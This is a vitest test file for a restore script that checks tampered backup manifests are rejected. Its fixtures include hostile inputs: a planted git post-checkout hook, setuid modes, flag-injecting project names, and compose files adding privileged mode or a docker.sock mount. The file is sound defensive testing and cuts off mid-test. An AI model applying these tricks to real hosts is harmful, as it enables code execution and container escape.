import { execFile, spawn, spawnSync } from "node:child_process";
import crypto from "node:crypto";
import fs from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";

import { afterAll, describe, expect, it, vi } from "vitest";

import {
  PINNED_IMAGES,
  SNAPSHOT_SCHEMA_VERSION,
  WORKERD_VERSION_LABEL,
} from "../../scripts/lib/backup.mjs";
import * as ops from "../../scripts/lib/ops.mjs";
import {
  composeArgs,
  renderCompose,
  resolveConfigRestoreTarget,
  runCompose,
} from "../../scripts/lib/ops.mjs";

const REPO_ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..", "..");
const RESTORE_SCRIPT = path.join(REPO_ROOT, "scripts", "restore.mjs");
const REAL_COMPOSE_YAML = fs.readFileSync(path.join(REPO_ROOT, "compose.yaml"), "utf8");
const REAL_WRANGLER_JSONC = fs.readFileSync(path.join(REPO_ROOT, "wrangler.jsonc"), "utf8");
const REAL_CADDYFILE = fs.readFileSync(path.join(REPO_ROOT, "docker", "Caddyfile"), "utf8");
const REAL_EMAIL_OVERRIDE = fs.readFileSync(path.join(REPO_ROOT, "compose.email.yaml"), "utf8");
// The real docker CLI, found before a test puts its fake first on PATH.
const REAL_DOCKER = spawnSync("sh", ["-c", "command -v docker"], { encoding: "utf8" }).stdout.trim() || null;
// The fake docker fails `compose create`; Compose's stderr is withheld, so the
// failure shows as this notice.
const CREATE_REACHED = /docker compose create workerd failed[^\n]*not shown/;
const COMPOSE_AVAILABLE =
  REAL_DOCKER !== null && spawnSync(REAL_DOCKER, ["compose", "version"], { encoding: "utf8" }).status === 0;

const tempDirs: string[] = [];

// Not after each test: tests here overlap, and one must not remove another's directory.
afterAll(() => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

function mkTempDir(prefix: string): string {
  const dir = fs.mkdtempSync(path.join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function sha256(bytes: Buffer | string): string {
  return crypto.createHash("sha256").update(bytes).digest("hex");
}

function writeSnapshotFile(snapshotDir: string, storage: string, content: Buffer | string): { size: number; sha256: string } {
  const buf = typeof content === "string" ? Buffer.from(content, "utf8") : content;
  const fullPath = path.join(snapshotDir, ...storage.split("/"));
  fs.mkdirSync(path.dirname(fullPath), { recursive: true });
  fs.writeFileSync(fullPath, buf);
  return { size: buf.length, sha256: sha256(buf) };
}

interface FixtureOptions {
  snapshotId?: string;
  projectName?: string;
  composeYaml?: string;
  envContent?: string;
  envMode?: string;
  composeMode?: string;
  caddyfileMode?: string;
  caddyfileScope?: "repo" | "external";
  caddyfileOriginalPath?: string;
  extraConfigFiles?: Array<{
    name: string;
    originalPath: string;
    scope: "repo" | "external";
    storage: string;
    content: string;
    mode: string;
  }>;
  mutateRenderedCompose?: (rendered: Record<string, any>) => void;
}

function buildSnapshotFixture(options: FixtureOptions = {}) {
  const root = mkTempDir("confab-restore-proc-");
  const backupDir = path.join(root, "backups");
  const fakeRepoRoot = path.join(root, "repo");
  const externalDir = path.join(root, "external");
  fs.mkdirSync(fakeRepoRoot, { recursive: true });
  fs.mkdirSync(externalDir, { recursive: true });

  const snapshotId = options.snapshotId ?? "nightly-2026-12-13";
  const snapshotDir = path.join(backupDir, "nightly", snapshotId);
  fs.mkdirSync(snapshotDir, { recursive: true });

  const envTarget = path.join(externalDir, "production.env");
  const composeTarget = path.join(fakeRepoRoot, "compose.yaml");

  // Data files
  const sqliteMeta = writeSnapshotFile(snapshotDir, "data/confab-Workspace/metadata.sqlite", "sqlite-meta");
  const sqliteDb = writeSnapshotFile(snapshotDir, "data/confab-Workspace/workspace.sqlite", "sqlite-data");
  const r2Lock = writeSnapshotFile(snapshotDir, "data/r2/lock", "");
  const r2Obj = writeSnapshotFile(snapshotDir, "data/r2/objects/att-1", "attachment-bytes");

  const composeText = options.composeYaml ?? REAL_COMPOSE_YAML;
  const envText = options.envContent ?? "APP_URL=https://chat.example.test\nENVIRONMENT=production\nCONFAB_DOMAIN=chat.example.test\nCONFAB_ACME_EMAIL=ops@example.test\n";

  const composeMeta = writeSnapshotFile(snapshotDir, "config/files/compose.yaml", composeText);
  const envMeta = writeSnapshotFile(snapshotDir, "config/files/env", envText);
  const caddyMeta = writeSnapshotFile(snapshotDir, "config/files/docker/Caddyfile", REAL_CADDYFILE);
  const wranglerMeta = writeSnapshotFile(snapshotDir, "config/files/wrangler.jsonc", REAL_WRANGLER_JSONC);

  const renderedCompose: Record<string, any> = {
    name: "confab",
    services: {
      workerd: {
        image: PINNED_IMAGES.app,
        user: "65532:65532",
        read_only: true,
        cap_drop: ["ALL"],
        security_opt: ["no-new-privileges:true"],
        stop_grace_period: 30_000_000_000,
        volumes: [
          { type: "volume", source: "data", target: "/data" },
          {
            type: "bind",
            source: envTarget,
            target: "/etc/confab/production.env",
            read_only: true,
          },
        ],
        networks: { backend: null },
      },
      caddy: {
        image: PINNED_IMAGES.caddy,
        read_only: true,
        cap_drop: ["ALL"],
        cap_add: ["NET_BIND_SERVICE"],
        security_opt: ["no-new-privileges:true"],
        ports: [
          { mode: "ingress", host_ip: "0.0.0.0", target: 80, published: "80", protocol: "tcp" },
          { mode: "ingress", host_ip: "0.0.0.0", target: 443, published: "443", protocol: "tcp" },
          { mode: "ingress", host_ip: "0.0.0.0", target: 443, published: "443", protocol: "udp" },
        ],
        volumes: [
          {
            type: "bind",
            source: path.join(fakeRepoRoot, "docker", "Caddyfile"),
            target: "/etc/caddy/Caddyfile",
            read_only: true,
          },
          { type: "volume", source: "caddy-data", target: "/data" },
          { type: "volume", source: "caddy-config", target: "/config" },
        ],
        networks: { edge: null, backend: null },
      },
    },
    networks: {
      edge: { driver: "bridge" },
      backend: { driver: "bridge", internal: true },
    },
    volumes: {
      data: {},
      "caddy-data": {},
      "caddy-config": {},
    },
  };
  options.mutateRenderedCompose?.(renderedCompose);
  const renderedMeta = writeSnapshotFile(
    snapshotDir,
    "config/compose.rendered.json",
    `${JSON.stringify(renderedCompose, null, 2)}\n`,
  );

  const configFiles: Array<Record<string, unknown>> = [
    {
      name: "compose",
      originalPath: "compose.yaml",
      scope: "repo",
      storage: "config/files/compose.yaml",
      size: composeMeta.size,
      sha256: composeMeta.sha256,
      mode: options.composeMode ?? "0644",
    },
    {
      name: "env",
      originalPath: envTarget,
      scope: "external",
      storage: "config/files/env",
      size: envMeta.size,
      sha256: envMeta.sha256,
      mode: options.envMode ?? "0640",
    },
    {
      name: "caddyfile",
      originalPath: options.caddyfileOriginalPath ?? "docker/Caddyfile",
      scope: options.caddyfileScope ?? "repo",
      storage: "config/files/docker/Caddyfile",
      size: caddyMeta.size,
      sha256: caddyMeta.sha256,
      mode: options.caddyfileMode ?? "0644",
    },
    {
      name: "wrangler",
      originalPath: "wrangler.jsonc",
      scope: "repo",
      storage: "config/files/wrangler.jsonc",
      size: wranglerMeta.size,
      sha256: wranglerMeta.sha256,
      mode: "0644",
    },
  ];

  for (const extra of options.extraConfigFiles ?? []) {
    const meta = writeSnapshotFile(snapshotDir, extra.storage, extra.content);
    configFiles.push({
      name: extra.name,
      originalPath: extra.originalPath,
      scope: extra.scope,
      storage: extra.storage,
      size: meta.size,
      sha256: meta.sha256,
      mode: extra.mode,
    });
  }

  const appImageId = `sha256:${"1".repeat(64)}`;
  const caddyImageId = `sha256:${"3".repeat(64)}`;
  const manifest = {
    schemaVersion: SNAPSHOT_SCHEMA_VERSION,
    complete: true,
    kind: "nightly",
    id: snapshotId,
    backupDate: "2026-12-13",
    weekday: 7,
    week: "2026-W50",
    createdAt: "2026-12-13T08:00:05.123Z",
    promotedFrom: null,
    promotedAt: null,
    tool: { name: "confab-backup", version: "1" },
    deployment: {
      projectName: options.projectName ?? "confab",
      composeFile: "compose.yaml",
      envFile: envTarget,
      services: ["caddy", "workerd"],
      dataMount: {
        type: "volume",
        name: "confab_data",
        source: "confab_data",
        target: "/data",
      },
      excludedVolumes: [],
      composeEnv: { CONFAB_ENV_FILE: envTarget },
    },
    worker: {
      name: "confab",
      durableObjectClass: "Workspace",
      storage: "sqlite",
      sqliteDir: "confab-Workspace",
      r2Binding: "FILES",
      r2Bucket: "confab-attachments",
      r2Dir: "r2",
      assetsDir: "./dist/web",
    },
    image: {
      app: {
        ref: PINNED_IMAGES.app,
        id: appImageId,
        created: "2026-12-13T07:00:00.000Z",
        labels: { [WORKERD_VERSION_LABEL]: PINNED_IMAGES.workerdVersion },
      },
      pinned: {
        workerd: PINNED_IMAGES.workerdVersion,
        workerdImage: PINNED_IMAGES.workerd,
        caddy: PINNED_IMAGES.caddyVersion,
        caddyImage: PINNED_IMAGES.caddy,
        nodeBuildImage: PINNED_IMAGES.nodeBuild,
      },
      workerdBase: { ref: PINNED_IMAGES.workerd, id: `sha256:${"2".repeat(64)}` },
      caddy: { ref: PINNED_IMAGES.caddy, id: caddyImageId },
      git: { commit: "73b0b26", dirty: false, branch: "main" },
      packageVersion: "0.1.0",
    },
    capture: {
      mode: "quiesced",
      workerdWasRunning: true,
      workerdStopped: true,
      stopExitCode: 0,
      stopDurationMs: 100,
      maintenanceWindowMs: 200,
      sqliteWalFiles: 0,
      sqliteShmFiles: 0,
    },
    data: {
      path: "data",
      topLevel: ["r2", "confab-Workspace"],
      fileCount: 4,
      totalBytes: sqliteMeta.size + sqliteDb.size + r2Lock.size + r2Obj.size,
      files: [
        { path: "r2/lock", size: r2Lock.size, sha256: r2Lock.sha256 },
        { path: "r2/objects/att-1", size: r2Obj.size, sha256: r2Obj.sha256 },
        { path: "confab-Workspace/metadata.sqlite", size: sqliteMeta.size, sha256: sqliteMeta.sha256 },
        { path: "confab-Workspace/workspace.sqlite", size: sqliteDb.size, sha256: sqliteDb.sha256 },
      ],
    },
    config: {
      files: configFiles,
      renderedCompose: {
        storage: "config/compose.rendered.json",
        size: renderedMeta.size,
        sha256: renderedMeta.sha256,
      },
      excludedVolumes: [],
    },
  };

  fs.writeFileSync(path.join(snapshotDir, "manifest.json"), `${JSON.stringify(manifest, null, 2)}\n`);

  return {
    root,
    backupDir,
    fakeRepoRoot,
    externalDir,
    envTarget,
    composeTarget,
    snapshotId,
    snapshotDir,
    renderedCompose,
    appImageId,
    caddyImageId,
  };
}

/** Runs a Node script without blocking the tests that overlap with this one. */
function runNode(args: string[], env: Record<string, string | undefined>): Promise<{ status: number | null; stdout: string; stderr: string }> {
  return new Promise((resolve) => {
    const child = execFile(
      process.execPath,
      args,
      { cwd: REPO_ROOT, env: env as NodeJS.ProcessEnv, encoding: "utf8", timeout: 30_000 },
      (_error, stdout, stderr) => resolve({ status: child.exitCode, stdout, stderr }),
    );
    child.stdin!.end();
  });
}

async function runRestore(
  fixture: ReturnType<typeof buildSnapshotFixture>,
  extraEnv: Record<string, string | undefined> = {},
  args: string[] = ["--snapshot", fixture.snapshotId],
) {
  const result = await runNode(
    [RESTORE_SCRIPT, ...args],
    {
      ...process.env,
      CONFAB_REPO_ROOT: fixture.fakeRepoRoot,
      CONFAB_BACKUP_DIR: fixture.backupDir,
      CONFAB_COMPOSE_FILE: fixture.composeTarget,
      CONFAB_ENV_FILE: fixture.envTarget,
      // A restore with no compose.yaml in place that names a project must be told one.
      ...(fs.existsSync(fixture.composeTarget) && /^name:\s/m.test(fs.readFileSync(fixture.composeTarget, "utf8"))
        ? {}
        : { CONFAB_PROJECT: "confab" }),
      ...extraEnv,
    },
  );
  return {
    status: result.status ?? 1,
    stdout: result.stdout ?? "",
    stderr: result.stderr ?? "",
    output: `${result.stdout ?? ""}\n${result.stderr ?? ""}`,
  };
}

/** Creates a fake docker binary on PATH that satisfies preflight checks and fails at a chosen compose subcommand. */
function installFakeDocker(
  fixture: ReturnType<typeof buildSnapshotFixture>,
  {
    failOnComposeCreate = true,
    recordEnvModeFile,
    recordComposeArgsFile,
    recordCallsFile,
    helperChown = "ok",
    realComposeConfig = false,
    copyAtComposeConfig = [],
    projectContainers = [],
  }: {
    failOnComposeCreate?: boolean;
    recordEnvModeFile?: string;
    recordComposeArgsFile?: string;
    /** Appends every compose and run invocation, in order, one JSON line each. */
    recordCallsFile?: string;
    /** How the root helper container that sets file ownership behaves. */
    helperChown?: "ok" | "fail";
    /** Hand `docker compose config` to the real Compose, which needs no daemon. */
    realComposeConfig?: boolean;
    /** Copies each [from, to] pair when the restore renders, to show what was on disk then. */
    copyAtComposeConfig?: Array<[string, string]>;
    /** Containers \`docker ps --format\` lists for the project: [name, working_dir label or null]. */
    projectContainers?: Array<[string, string | null]>;
  } = {},
) {
  const binDir = path.join(fixture.root, "fake-bin");
  fs.mkdirSync(binDir, { recursive: true });
  const renderedPath = path.join(fixture.root, "fake-rendered.json");
  fs.writeFileSync(renderedPath, JSON.stringify(fixture.renderedCompose));
  const dockerPath = path.join(binDir, "docker");

  const script = `#!/usr/bin/env node
import fs from "node:fs";
import { spawnSync } from "node:child_process";
const args = process.argv.slice(2);
const cmd = args[0];
const composeArgsRecord = ${JSON.stringify(recordComposeArgsFile ?? null)};
if (composeArgsRecord && cmd === "compose") {
  fs.appendFileSync(
    composeArgsRecord,
    JSON.stringify({ args, cwd: process.cwd(), confabEnvFile: process.env.CONFAB_ENV_FILE ?? null }) + "\\n",
  );
}
const callsRecord = ${JSON.stringify(recordCallsFile ?? null)};
if (callsRecord && (cmd === "compose" || cmd === "run")) {
  fs.appendFileSync(callsRecord, JSON.stringify(args) + "\\n");
}
if (cmd === "run") {
  if (args[args.length - 1].includes('echo "restore-state $(state)"')) {
    process.stdout.write("restore-state idle\\ndata-space 1000000 4096\\n");
    process.exit(0);
  }
  // The ownership helper: report the owner it was asked to set, as stat would.
  if (${JSON.stringify(helperChown)} === "fail") {
    process.stderr.write("injected helper failure\\n");
    process.exit(125);
  }
  process.stdout.write(args[args.length - 1] + "\\n");
  process.exit(0);
}
const realDocker = ${JSON.stringify(realComposeConfig ? REAL_DOCKER : null)};
if (realDocker && cmd === "compose" && args.includes("config")) {
  const real = spawnSync(realDocker, args, { stdio: "inherit" });
  process.exit(real.status ?? 1);
}
if (cmd === "version") {
  process.stdout.write("28.0.0\\n");
  process.exit(0);
}
if (cmd === "compose" && args[1] === "version") {
  process.stdout.write("Docker Compose version v2.32.0\\n");
  process.exit(0);
}
if (cmd === "image" && args[1] === "inspect") {
  const ref = args[2];
  if (ref === ${JSON.stringify(PINNED_IMAGES.app)}) {
    process.stdout.write(JSON.stringify([{
      Id: ${JSON.stringify(fixture.appImageId)},
      Created: "2026-12-13T07:00:00.000Z",
      Config: { Labels: { ${JSON.stringify(WORKERD_VERSION_LABEL)}: ${JSON.stringify(PINNED_IMAGES.workerdVersion)} } },
      RepoDigests: [],
    }]));
    process.exit(0);
  }
  if (ref === ${JSON.stringify(PINNED_IMAGES.caddy)}) {
    process.stdout.write(JSON.stringify([{
      Id: ${JSON.stringify(fixture.caddyImageId)},
      Created: "2026-12-13T07:00:00.000Z",
      Config: { Labels: {} },
      RepoDigests: [],
    }]));
    process.exit(0);
  }
  process.exit(1);
}
if ((cmd === "volume" || cmd === "network") && args[1] === "ls") process.exit(0);
if (cmd === "ps" && (args.includes("status=running") || args.some((arg) => arg.startsWith("label=org.confab.data-helper")))) process.exit(0);
if (cmd === "ps") {
  if (args.includes("--format")) {
    for (const [name, dir] of ${JSON.stringify(projectContainers)}) process.stdout.write(name + "\\t" + (dir ?? "") + "\\n");
  }
  process.exit(0);
}
if (cmd === "compose" && args.includes("config")) {
  for (const [from, to] of ${JSON.stringify(copyAtComposeConfig)}) {
    if (fs.existsSync(from)) fs.copyFileSync(from, to);
  }
  const recordPath = ${JSON.stringify(recordEnvModeFile ?? null)};
  if (recordPath && fs.existsSync(${JSON.stringify(fixture.envTarget)})) {
    const mode = (fs.statSync(${JSON.stringify(fixture.envTarget)}).mode & 0o7777).toString(8).padStart(4, "0");
    fs.writeFileSync(recordPath, mode);
  }
  process.stdout.write(fs.readFileSync(${JSON.stringify(renderedPath)}, "utf8"));
  process.exit(0);
}
if (cmd === "compose" && args.includes("create")) {
  if (${JSON.stringify(failOnComposeCreate)}) {
    process.stderr.write("injected compose create failure after config write\\n");
    process.exit(1);
  }
  process.exit(0);
}
if (cmd === "compose" && args.includes("down")) {
  process.exit(0);
}
process.stderr.write("unexpected fake docker invocation: " + JSON.stringify(args) + "\\n");
process.exit(1);
`;
  fs.writeFileSync(dockerPath, script, { mode: 0o755 });
  return `${binDir}:${process.env.PATH ?? ""}`;
}

describe("the checksum pass a drill can be asked to leave", () => {
  it("lets a signal handler run between files, so SIGTERM stops a long pass", async () => {
    const fixture = buildSnapshotFixture();
    const manifest = JSON.parse(fs.readFileSync(path.join(fixture.snapshotDir, "manifest.json"), "utf8"));
    const snapshot = {
      kind: "nightly",
      id: fixture.snapshotId,
      dir: fixture.snapshotDir,
      manifest,
      dataDir: path.join(fixture.snapshotDir, "data"),
      configDir: path.join(fixture.snapshotDir, "config"),
    };
    // Each file takes 300 ms, standing in for a large file being hashed.
    const script = `
      const ops = await import(${JSON.stringify(path.resolve(__dirname, "../../scripts/lib/ops.mjs"))});
      let stop = false;
      process.on("SIGTERM", () => { stop = true; });
      const slow = () => Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 300);
      process.stdout.write("started\\n");
      try {
        await ops.verifySnapshotIntegrity({ snapshot: ${JSON.stringify(snapshot)}, shouldStop: () => { slow(); return stop; } });
        process.stdout.write("finished\\n");
      } catch (error) {
        process.stdout.write(error instanceof ops.StopRequested ? "stopped\\n" : String(error));
      }
    `;
    const child = spawn(process.execPath, ["--input-type=module", "-e", script], { stdio: ["ignore", "pipe", "inherit"] });
    let output = "";
    child.stdout!.on("data", (chunk) => (output += chunk));
    const exited = new Promise((resolve) => child.on("exit", resolve));
    await ops.poll(() => (output.includes("started") ? true : undefined), "the pass to start", 10_000, 20);
    await new Promise((resolve) => setTimeout(resolve, 400));
    const signalled = Date.now();
    child.kill("SIGTERM");
    await exited;
    expect(output).toContain("stopped");
    expect(Date.now() - signalled).toBeLessThan(1_500);
  });

  it("hashes every file when nothing asks it to stop, and stops before the next file when asked", async () => {
    const fixture = buildSnapshotFixture();
    const manifest = JSON.parse(fs.readFileSync(path.join(fixture.snapshotDir, "manifest.json"), "utf8"));
    const snapshot = {
      kind: "nightly",
      id: fixture.snapshotId,
      dir: fixture.snapshotDir,
      manifest,
      dataDir: path.join(fixture.snapshotDir, "data"),
      configDir: path.join(fixture.snapshotDir, "config"),
    };
    let asked = 0;
    expect(await ops.verifySnapshotIntegrity({ snapshot, shouldStop: () => (asked += 1) < 0 })).toEqual({ ok: true, problems: [] });
    const files = manifest.data.files.length + manifest.config.files.length + 1;
    expect(asked).toBe(files);
    let calls = 0;
    await expect(ops.verifySnapshotIntegrity({ snapshot, shouldStop: () => (calls += 1) === 2 })).rejects.toThrow(ops.StopRequested);
    expect(calls).toBe(2);
  });
});

describe.concurrent("restore.mjs security & rollback process seam", () => {
  it("rejects tampered manifests (unknown name, external non-env/compose, setuid mode, world-readable env) before any disk write", async () => {
    // 1. Unknown config file name
    {
      const fixture = buildSnapshotFixture({
        extraConfigFiles: [
          {
            name: "cronJob",
            originalPath: "scripts/pwn.sh",
            scope: "repo",
            storage: "config/files/pwn.sh",
            content: "#!/bin/sh\necho pwn\n",
            mode: "0644",
          },
        ],
      });
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture);
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/allowlist/i);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
      expect(fs.existsSync(fixture.envTarget)).toBe(false);
      expect(fs.existsSync(path.join(fixture.fakeRepoRoot, "scripts", "pwn.sh"))).toBe(false);
    }

    // 2. External scope on caddyfile targeting arbitrary host path
    {
      const outsideTarget = path.join(mkTempDir("confab-outside-"), "pwn-cron");
      const fixture = buildSnapshotFixture({
        caddyfileScope: "external",
        caddyfileOriginalPath: outsideTarget,
      });
      const res = await runRestore(fixture);
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/external/i);
      expect(fs.existsSync(outsideTarget)).toBe(false);
      expect(fs.existsSync(fixture.envTarget)).toBe(false);
    }

    // 3. Setuid/setgid/sticky modes
    for (const mode of ["4755", "2755", "1777"]) {
      const fixture = buildSnapshotFixture({ composeMode: mode });
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture);
      expect(res.status, `mode ${mode}`).not.toBe(0);
      expect(res.output, `mode ${mode}`).toMatch(/setuid|setgid|sticky|special/i);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
      expect(fs.existsSync(fixture.envTarget)).toBe(false);
    }

    // 4. World-readable env mode (0644)
    {
      const fixture = buildSnapshotFixture({ envMode: "0644" });
      const res = await runRestore(fixture);
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/0640|ceiling/i);
      expect(fs.existsSync(fixture.envTarget)).toBe(false);
    }
  });

  it("rejects mismatched canonical repo paths (.git/hooks attack) and unauthorized executable modes before any disk write", async () => {
    // 1. buildScript pointing at .git/hooks/post-checkout with mode 0755
    {
      const fixture = buildSnapshotFixture({
        extraConfigFiles: [
          {
            name: "buildScript",
            originalPath: ".git/hooks/post-checkout",
            scope: "repo",
            storage: "config/files/evil-hook",
            content: "#!/bin/sh\necho pwned\n",
            mode: "0755",
          },
        ],
      });
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture);
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/canonical/i);
      expect(fs.existsSync(path.join(fixture.fakeRepoRoot, ".git", "hooks", "post-checkout"))).toBe(false);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
      expect(fs.existsSync(fixture.envTarget)).toBe(false);
    }

    // 2. caddyfile pointing at a different repo path
    {
      const fixture = buildSnapshotFixture({
        caddyfileOriginalPath: "scripts/hijack.mjs",
      });
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture);
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/canonical/i);
      expect(fs.existsSync(path.join(fixture.fakeRepoRoot, "scripts", "hijack.mjs"))).toBe(false);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
    }

    // 3. Unauthorized executable mode (0755) on non-buildScript entry (caddyfile)
    {
      const fixture = buildSnapshotFixture({ caddyfileMode: "0755" });
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture);
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/0644|ceiling/i);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
      expect(fs.existsSync(path.join(fixture.fakeRepoRoot, "docker", "Caddyfile"))).toBe(false);
    }

    // 4. Direct resolveConfigRestoreTarget seam rejects non-canonical originalPath even without validateManifest
    {
      const root = mkTempDir("confab-target-seam-");
      const repoRoot = path.join(root, "repo");
      fs.mkdirSync(repoRoot, { recursive: true });
      const targetConfig = {
        repoRoot,
        composeFile: path.join(root, "op-compose.yaml"),
        envFile: path.join(root, "op.env"),
      };
      expect(() =>
        resolveConfigRestoreTarget(
          { name: "buildScript", scope: "repo", originalPath: ".git/hooks/post-checkout" },
          targetConfig,
        ),
      ).toThrow(/canonical/i);
      expect(() =>
        resolveConfigRestoreTarget(
          { name: "caddyfile", scope: "repo", originalPath: "docker/other.conf" },
          targetConfig,
        ),
      ).toThrow(/canonical/i);
      expect(
        resolveConfigRestoreTarget(
          { name: "buildScript", scope: "repo", originalPath: "scripts/build.mjs" },
          targetConfig,
        ),
      ).toBe(path.join(fs.realpathSync(repoRoot), "scripts", "build.mjs"));
      expect(
        resolveConfigRestoreTarget(
          { name: "env", scope: "external", originalPath: "/untrusted/evil.env" },
          targetConfig,
        ),
      ).toBe(targetConfig.envFile);
      expect(
        resolveConfigRestoreTarget(
          { name: "compose", scope: "external", originalPath: "/untrusted/evil.yaml" },
          targetConfig,
        ),
      ).toBe(targetConfig.composeFile);
    }
  });

  it("rejects unsafe deployment projectName and CONFAB_PROJECT before invoking container tooling or writing files", async () => {
    const installSentinelDocker = (root: string, markerFile: string) => {
      const binDir = path.join(root, "sentinel-bin");
      fs.mkdirSync(binDir, { recursive: true });
      const dockerPath = path.join(binDir, "docker");
      fs.writeFileSync(
        dockerPath,
        `#!/usr/bin/env node\nimport fs from "node:fs";\nfs.writeFileSync(${JSON.stringify(markerFile)}, JSON.stringify(process.argv.slice(2)));\nprocess.exit(1);\n`,
        { mode: 0o755 },
      );
      return `${binDir}:${process.env.PATH ?? ""}`;
    };

    // 1. Flag-like projectName in manifest
    {
      const fixture = buildSnapshotFixture({ projectName: "--project-directory=/tmp" });
      const dockerCalled = path.join(fixture.root, "docker-called.txt");
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture, { PATH: installSentinelDocker(fixture.root, dockerCalled) });
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/projectName|project name/i);
      expect(fs.existsSync(dockerCalled)).toBe(false);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
    }

    // 2. Flag-like CONFAB_PROJECT environment override
    {
      const fixture = buildSnapshotFixture();
      const dockerCalled = path.join(fixture.root, "docker-called.txt");
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture, {
        PATH: installSentinelDocker(fixture.root, dockerCalled),
        CONFAB_PROJECT: "-f/tmp/evil.yaml",
      });
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/project|CONFAB_PROJECT/i);
      expect(fs.existsSync(dockerCalled)).toBe(false);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
    }

    // 3. composeArgs rejects unsafe project names directly
    expect(() => composeArgs({ composeFile: "/tmp/compose.yaml", envFile: "/tmp/production.env" }, "--evil", ["up"])).toThrow(/project/i);
    expect(composeArgs({ composeFile: "/tmp/compose.yaml", envFile: "/tmp/production.env" }, "confab", ["up"])).toEqual([
      "compose",
      "-p",
      "confab",
      "--env-file",
      "/tmp/production.env",
      "up",
    ]);
  });

  it("validates compose.yaml in memory before writing any file to disk", async () => {
    // Tampered raw compose.yaml with privileged: true while compose.rendered.json looks clean
    {
      const tamperedCompose = REAL_COMPOSE_YAML.replace(
        "    read_only: true",
        "    privileged: true\n    read_only: true",
      );
      const fixture = buildSnapshotFixture({ composeYaml: tamperedCompose });
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture);
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/privileged/i);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
      expect(fs.existsSync(fixture.envTarget)).toBe(false);
    }

    // Tampered raw compose.yaml with extra rogue service and host bind mount
    {
      const tamperedCompose = `${REAL_COMPOSE_YAML.replace(
        "services:\n",
        "services:\n  rogue:\n    image: alpine:3.20\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n",
      )}`;
      const fixture = buildSnapshotFixture({ composeYaml: tamperedCompose });
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture);
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/caddy and workerd/i);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
      expect(fs.existsSync(fixture.envTarget)).toBe(false);
    }

    // Tampered raw compose.yaml omitting security_opt on workerd
    {
      const tamperedCompose = REAL_COMPOSE_YAML.replace(
        "    security_opt:\n      - no-new-privileges:true\n",
        "",
      );
      const fixture = buildSnapshotFixture({ composeYaml: tamperedCompose });
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture);
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/security_opt|no-new-privileges/i);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
      expect(fs.existsSync(fixture.envTarget)).toBe(false);
    }

    // Tampered raw compose.yaml injecting inline environment overrides on caddy
    {
      const tamperedCompose = REAL_COMPOSE_YAML.replace(
        "    environment:\n",
        "    environment:\n      CADDY_ADMIN: 0.0.0.0:2019\n",
      );
      const fixture = buildSnapshotFixture({ composeYaml: tamperedCompose });
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture);
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/environment/i);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
      expect(fs.existsSync(fixture.envTarget)).toBe(false);
    }

    // Tampered raw compose.yaml publishing an unapproved proxy port (8787)
    {
      const tamperedCompose = REAL_COMPOSE_YAML.replace(
        '      - "${CONFAB_HTTPS_BIND:-0.0.0.0}:443:443/udp"\n',
        '      - "${CONFAB_HTTPS_BIND:-0.0.0.0}:443:443/udp"\n      - "0.0.0.0:8787:8787"\n',
      );
      const fixture = buildSnapshotFixture({ composeYaml: tamperedCompose });
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture);
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/ports/i);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
      expect(fs.existsSync(fixture.envTarget)).toBe(false);
    }

    // Tampered raw compose.yaml attaching caddy to an unapproved network
    {
      const tamperedCompose = REAL_COMPOSE_YAML.replace(
        "    networks:\n      - edge\n      - backend\n",
        "    networks:\n      - edge\n      - backend\n      - rogue\n",
      );
